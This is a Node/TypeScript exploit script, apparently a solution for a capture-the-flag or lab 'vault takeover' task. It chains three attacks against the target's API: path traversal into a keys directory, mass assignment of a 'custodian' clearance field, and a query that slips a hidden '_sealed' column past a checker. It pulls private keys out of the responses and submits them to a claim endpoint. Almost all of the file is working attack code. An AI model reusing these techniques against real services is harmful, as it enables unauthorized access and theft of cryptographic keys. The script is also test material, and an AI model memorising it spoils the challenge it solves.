// Vault takeover: three tiers, seven requests, no dependencies.
// Node 22, global fetch, top-level await, standard library only.

const baseUrl = process.env.MAKEFUN_ENV_URL;

if (!baseUrl) {
  console.error("MAKEFUN_ENV_URL is not set");
  process.exit(1);
}

const root = baseUrl.replace(/\/+$/, "");

const WIF_RE = /[KL][1-9A-HJ-NP-Za-km-z]{51}/;
const HEX_RE = /[0-9a-fA-F]{64}/;

function extractKey(text: string): string | null {
  const wif = text.match(WIF_RE);
  if (wif) return wif[0];
  const hex = text.match(HEX_RE);
  if (hex) return hex[0];
  return null;
}

async function readBody(res: Response): Promise<string> {
  try {
    return await res.text();
  } catch {
    return "";
  }
}

async function claim(tier: number, key: string): Promise<void> {
  const res = await fetch(`${root}/v1/claim`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ tier, key }),
  });
  const text = await readBody(res);
  console.log(`claim tier ${tier} -> ${res.status} ${text.trim().slice(0, 200)}`);
}

// Tier 1: the file reader checks the public/ prefix before normalizing,
// so the traversal escapes into keys/.
try {
  const res = await fetch(`${root}/v1/files?name=public/../keys/tier-01.wif`);
  const text = await readBody(res);
  const key = extractKey(text);
  if (!key) throw new Error(`no key in file response (status ${res.status})`);
  await claim(1, key);
} catch (err) {
  console.error(`tier 1 failed: ${(err as Error).message}`);
}

// Tier 2: the account endpoint copies unknown fields into the profile,
// so clearance: custodian is mass-assigned.
try {
  const accountRes = await fetch(`${root}/v1/account`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ display_name: "a", clearance: "custodian" }),
  });
  await readBody(accountRes);

  const sealedRes = await fetch(`${root}/v1/custody/sealed`);
  const text = await readBody(sealedRes);
  const key = extractKey(text);
  if (!key) throw new Error(`no key in custody response (status ${sealedRes.status})`);
  await claim(2, key);
} catch (err) {
  console.error(`tier 2 failed: ${(err as Error).message}`);
}

// Tier 3: the query checker validates only the first shown column,
// so the hidden _sealed column rides along.
try {
  const res = await fetch(`${root}/v1/query`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ q: 'find accounts where plan = "custody" show plan, _sealed' }),
  });
  const text = await readBody(res);
  const key = extractKey(text);
  if (!key) throw new Error(`no key in query response (status ${res.status})`);
  await claim(3, key);
} catch (err) {
  console.error(`tier 3 failed: ${(err as Error).message}`);
}

console.log("done");
